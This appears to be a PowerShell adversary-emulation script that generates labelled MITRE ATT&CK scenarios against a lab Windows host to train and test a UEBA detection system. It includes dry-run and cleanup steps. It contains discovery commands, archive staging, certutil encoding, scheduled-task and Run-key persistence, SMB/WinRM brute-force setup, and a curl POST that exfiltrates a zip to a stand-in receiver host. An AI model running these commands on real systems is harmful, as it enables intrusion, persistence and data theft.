#Requires -RunAsAdministrator
<#
.SYNOPSIS
    Atomic Red Team & MITRE ATT&CK Simulation Script - Windows v3.0 (Rev v1.2)
.DESCRIPTION
    Skrip pembangkit skenario serangan terkendali untuk UEBA Sentinel v3.0 (Opsi W-1 · 18F Windows).
    Target utama: WIN-NEW-03 (setelah seluruh 5 akun berstatus MATURE >= 50 jendela bersih).
    Terpisah 100% dari ueba_windows_daemon.py. Gunakan -DryRun untuk verifikasi aman tanpa eksekusi.
.EXAMPLE
    .\run_win_attack_scenario.ps1 -Scenario A -TargetUser user_01 -AgentId WIN-NEW-03 -DryRun
    .\run_win_attack_scenario.ps1 -Scenario D -TargetUser user_05 -AgentId WIN-NEW-03 -KaliReceiver "http://100.x.y.z:8888/sync" -DryRun
#>
[CmdletBinding()]
param(
    [Parameter(Mandatory = $true)]
    [ValidateSet("A", "B", "C", "C-benign", "D")]
    [string]$Scenario,

    [Parameter(Mandatory = $true)]
    [ValidatePattern('^[A-Za-z0-9._-]{1,32}$')]
    [string]$TargetUser,

    [Parameter(Mandatory = $false)]
    [ValidatePattern('^[A-Za-z0-9._-]{1,64}$')]
    [string]$AgentId = "WIN-NEW-03",

    [Parameter(Mandatory = $false)]
    [ValidateSet("xgb_train", "test_known", "normal_test", "test_zero_day")]
    [string]$SplitRole = "test_known",

    [Parameter(Mandatory = $false)]
    [string]$KaliTailscaleIp = "100.x.y.z",

    [Parameter(Mandatory = $false)]
    [string]$TargetTailscaleIp = "100.x.y.w",

    [Parameter(Mandatory = $false)]
    [string]$KaliReceiver = "http://100.x.y.z:8888/sync",

    [Parameter(Mandatory = $false)]
    [switch]$MinimalSmbOnly,

    [Parameter(Mandatory = $false)]
    [switch]$DryRun
)

$ErrorActionPreference = "Continue"

# Kunci isolasi split_role sesuai protokol anti-data leakage
$IsZeroDay = $false
if ($Scenario -eq "C-benign") {
    $SplitRole = "normal_test"
} elseif ($Scenario -eq "D") {
    $IsZeroDay = $true
    $SplitRole = "test_zero_day"
}

if (-not $DryRun) {
    if ($Scenario -eq "C" -and ($KaliTailscaleIp -eq "100.x.y.z" -or (-not $MinimalSmbOnly -and $TargetTailscaleIp -eq "100.x.y.w"))) {
        throw "[ERROR] Ganti -KaliTailscaleIp / -TargetTailscaleIp dari placeholder ke IP Tailscale aktif."
    }
    if ($Scenario -eq "D" -and $KaliReceiver -like "*100.x.y.z*") {
        throw "[ERROR] Ganti -KaliReceiver dari placeholder ($KaliReceiver) ke IP Tailscale Kali Linux aktif."
    }
}

$TsCompact = (Get-Date).ToUniversalTime().ToString("yyyyMMddTHHmmssZ")
$StartUtc = (Get-Date).ToUniversalTime().ToString("yyyy-MM-ddTHH:mm:ssZ")
$SessionId = "atk-win-$($AgentId.ToLower())-sc$Scenario-$TargetUser-$TsCompact"
$ExpId = "exp-$TsCompact-win-sc$Scenario"

$KeyPath = "C:\ProgramData\UEBA-Sim\keys\$TargetUser\sim_key"
$StageZip = "C:\Temp\report_archive_q4.zip"
$EncodedOut = "C:\Temp\sync_cache.b64"
$TaskName = "SystemDiagSync"
$RegPath = "HKCU:\Software\Microsoft\Windows\CurrentVersion\Run"
$RegName = "OfficeSyncHelper"
$FwRuleName = "UEBA-Temp-Kali-ScenC"
$GroundTruthDir = "C:\ProgramData\UEBA-Sim"
$GroundTruthPath = Join-Path $GroundTruthDir "attack_sessions.jsonl"

$Executed = New-Object System.Collections.Generic.List[string]
$ExpectedMitre = @()
$SubtechRef = @()
$FwCreated = $false
$NetUseAttempted = $false
$ScenDStarted = $false
$CleanupVerified = $false

function Invoke-SingleUserSession {
    param([Parameter(Mandatory = $true)][string]$PsScriptBody)

    $lines = $PsScriptBody -split "`r?`n" | Where-Object {
        $t = $_.Trim()
        ($t -ne "") -and (-not $t.StartsWith("#")) -and (-not $t.StartsWith("Start-Sleep"))
    }
    foreach ($ln in $lines) {
        $script:Executed.Add($ln.Trim())
    }

    if ($DryRun) {
        Write-Host "=== [DRY-RUN SINGLE SSH SESSION: $TargetUser@127.0.0.1 (-i $KeyPath)] ==="
        Write-Host $PsScriptBody
        Write-Host "=== [END DRY-RUN] ==="
    } else {
        if (-not (Test-Path $KeyPath)) {
            throw "[ERROR] SSH key tidak ditemukan: $KeyPath"
        }
        # Alirkan perintah lewat stdin PowerShell agar kutip ganda bersarang tidak pernah pecah di cmd.exe
        ($PsScriptBody + "`n") | & ssh.exe -i $KeyPath -o IdentitiesOnly=yes -o BatchMode=yes -o StrictHostKeyChecking=no `
            "$TargetUser@127.0.0.1" "powershell.exe -NoProfile -NonInteractive -Command -" 2>$null
    }
}

try {
    # TAHAP 1: CHECK PREREQS (Pastikan C:\Temp ada dan dapat ditulis oleh user_01..05)
    if (-not $DryRun) {
        if (-not (Test-Path "C:\Temp")) {
            New-Item -ItemType Directory -Path "C:\Temp" -Force | Out-Null
        }
        & icacls.exe "C:\Temp" /grant "Users:(OI)(CI)M" /Q | Out-Null
        if (-not (Test-Path $GroundTruthDir)) {
            New-Item -ItemType Directory -Path $GroundTruthDir -Force | Out-Null
        }
    }

    # TAHAP 2: ATOMIC EXECUTION (1 Sesi SSH Tunggal per Skenario)
    switch ($Scenario) {
        "A" {
            $ExpectedMitre = @("T1087", "T1082")
            $SubtechRef = @("T1087.001", "T1069.001", "T1082")
            $Body = @"
whoami /all
Start-Sleep -Seconds 5
net localgroup administrators
Start-Sleep -Seconds 5
net user
Start-Sleep -Seconds 5
systeminfo | Select-Object -First 20
Start-Sleep -Seconds 5
Get-Acl C:\UEBA-Lab\Restricted | Format-List
"@
            Invoke-SingleUserSession $Body
        }

        "B" {
            $ExpectedMitre = @("T1083", "T1560")
            $SubtechRef = @("T1083", "T1560.001")
            $Body = @"
try { Get-ChildItem 'C:\UEBA-Lab\Restricted' -ErrorAction Stop } catch {}
Start-Sleep -Seconds 5
try { Get-Content 'C:\UEBA-Lab\Restricted\payroll_records.csv' -ErrorAction Stop } catch {}
Start-Sleep -Seconds 6
tar.exe -a -cf '$StageZip' 'C:\UEBA-Lab\Shared\Reports'
"@
            Invoke-SingleUserSession $Body
        }

        "C" {
            if ($MinimalSmbOnly) {
                $ExpectedMitre = @("T1110")
                $SubtechRef = @("T1110.001", "T1078.003")
            } else {
                $ExpectedMitre = @("T1110", "T1021", "T1087")
                $SubtechRef = @("T1110.001", "T1021.002", "T1078.003", "T1087.001")
            }

            if ($DryRun) {
                Write-Host "[DRY-RUN] Buat firewall sementara $FwRuleName (TCP 445,5985 khusus RemoteAddress $KaliTailscaleIp), tunggu serangan SMB/WinRM dari Kali Linux, lalu hapus rule di finally."
                $Executed.Add("New-NetFirewallRule $FwRuleName (TCP 445,5985 <- $KaliTailscaleIp) + Kali SMB/WinRM brute force & off-hours logon")
                if (-not $MinimalSmbOnly) {
                    $PostBody = @"
whoami /all
Start-Sleep -Seconds 4
net user
Start-Sleep -Seconds 4
net use \\$TargetTailscaleIp\IPC$ 2>`$null
"@
                    Invoke-SingleUserSession $PostBody
                }
            } else {
                New-NetFirewallRule -DisplayName $FwRuleName -Direction Inbound -Protocol TCP -LocalPort 445, 5985 `
                    -RemoteAddress $KaliTailscaleIp -Action Allow -Profile Any | Out-Null
                $FwCreated = $true
                $Executed.Add("Kali SMB/WinRM brute force (EID 4625) + off-hours network logon (EID 4624 LogonType=3) from $KaliTailscaleIp")
                Write-Host "[READY] Firewall sementara dibuka KHUSUS untuk $KaliTailscaleIp (TCP 445, 5985)."
                Write-Host "Jalankan >= 4x gagal logon + 1x logon berhasil dari Kali Linux ke $TargetUser sekarang."
                Write-Host "Tekan ENTER setelah selesai untuk melanjutkan (sesi pasca-kompromi bila aktif) & cleanup otomatis..."
                Read-Host | Out-Null
                if (-not $MinimalSmbOnly) {
                    $NetUseAttempted = $true
                    $PostBody = @"
whoami /all
Start-Sleep -Seconds 4
net user
Start-Sleep -Seconds 4
net use \\$TargetTailscaleIp\IPC$ 2>`$null
"@
                    Invoke-SingleUserSession $PostBody
                }
            }
        }

        "C-benign" {
            $ExpectedMitre = @()
            $SubtechRef = @()
            $Body = @"
Get-ChildItem 'C:\UEBA-Lab\Personal\$TargetUser' | Out-Null
Start-Sleep -Seconds 8
sort.exe 'C:\UEBA-Lab\Personal\$TargetUser\work_metrics.csv' /O 'C:\UEBA-Lab\Personal\$TargetUser\sorted_$TargetUser.csv'
Start-Sleep -Seconds 8
findstr.exe VERIFIED 'C:\UEBA-Lab\Personal\$TargetUser\work_notes.txt' | Out-Null
"@
            Invoke-SingleUserSession $Body
        }

        "D" {
            $ExpectedMitre = @("T1059.001", "T1105", "T1560", "T1053.005", "T1547.001", "T1041")
            $SubtechRef = @("T1059.001", "T1105", "T1140", "T1560.001", "T1053.005", "T1547.001", "T1041")
            $EncodedPayload = [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes("Get-Date; hostname"))
            if (-not $DryRun) {
                $ScenDStarted = $true
            }
            # Endpoint /sync menjaga Zero Textual Label Leakage; T1041 Windows disinkronkan via Tahap B (Opsi 3B) di config/ueba_rules.json.
            # Alternatif sementara bila aturan belum diperbarui: kirim ke http://<IP_KALI>:8888/upload.
            $Body = @"
powershell.exe -NoProfile -EncodedCommand $EncodedPayload
Start-Sleep -Seconds 5
tar.exe -a -cf '$StageZip' 'C:\UEBA-Lab\Personal\$TargetUser'
Start-Sleep -Seconds 5
certutil.exe -f -encode '$StageZip' '$EncodedOut'
Start-Sleep -Seconds 5
schtasks.exe /create /tn '$TaskName' /tr 'cmd.exe /c exit 0' /sc DAILY /st 23:59 /f
Start-Sleep -Seconds 5
Set-ItemProperty -Path '$RegPath' -Name '$RegName' -Value 'cmd.exe /c exit 0'
Start-Sleep -Seconds 5
curl.exe -s -X POST --data-binary '@$StageZip' '$KaliReceiver' | Out-Null
"@
            Invoke-SingleUserSession $Body
        }
    }
}
finally {
    # TAHAP 3: GUARANTEED CLEANUP
    if ($DryRun) {
        $CleanupVerified = $true
    } else {
        $ok = $true
        Remove-Item -Path $StageZip, $EncodedOut -Force -ErrorAction SilentlyContinue
        if ((Test-Path $StageZip) -or (Test-Path $EncodedOut)) {
            $ok = $false
        }
        if ($FwCreated) {
            Remove-NetFirewallRule -DisplayName $FwRuleName -ErrorAction SilentlyContinue
            if (Get-NetFirewallRule -DisplayName $FwRuleName -ErrorAction SilentlyContinue) {
                $ok = $false
            }
        }
        if ($Scenario -eq "C" -and $NetUseAttempted) {
            & net.exe use "\\$TargetTailscaleIp\IPC$" /delete /y 2>$null | Out-Null
        }
        if ($Scenario -eq "D" -and $ScenDStarted -and (Test-Path $KeyPath)) {
            $CleanupBody = @"
schtasks.exe /delete /tn '$TaskName' /f 2>`$null
Remove-ItemProperty -Path '$RegPath' -Name '$RegName' -ErrorAction SilentlyContinue
"@
            ($CleanupBody + "`n") | & ssh.exe -i $KeyPath -o IdentitiesOnly=yes -o BatchMode=yes -o StrictHostKeyChecking=no `
                "$TargetUser@127.0.0.1" "powershell.exe -NoProfile -NonInteractive -Command -" 2>$null
        }
        $CleanupVerified = $ok
    }

    $EndUtc = (Get-Date).ToUniversalTime().ToString("yyyy-MM-ddTHH:mm:ssZ")
    $Record = [ordered]@{
        session_id              = $SessionId
        experiment_id           = $ExpId
        agent_id                = $AgentId
        os_type                 = "windows_v3"
        user_id                 = $TargetUser
        scenario_id             = "Scenario_$Scenario"
        split_role              = $SplitRole
        is_zero_day             = $IsZeroDay
        start_utc               = $StartUtc
        end_utc                 = $EndUtc
        commands_executed       = $Executed.ToArray()
        expected_mitre          = @($ExpectedMitre)
        mitre_subtechniques_ref = @($SubtechRef)
        cleanup_verified        = $CleanupVerified
        dry_run                 = [bool]$DryRun
    } | ConvertTo-Json -Depth 4 -Compress

    if ($DryRun) {
        Write-Host $Record
    } else {
        if (-not (Test-Path $GroundTruthDir)) {
            New-Item -ItemType Directory -Path $GroundTruthDir -Force | Out-Null
        }
        $Utf8NoBom = New-Object System.Text.UTF8Encoding($false)
        [System.IO.File]::AppendAllText($GroundTruthPath, $Record + "`n", $Utf8NoBom)
        Write-Host "[OK] Ground truth ditulis ke $GroundTruthPath (session_id=$SessionId, cleanup_verified=$CleanupVerified)"
    }
}
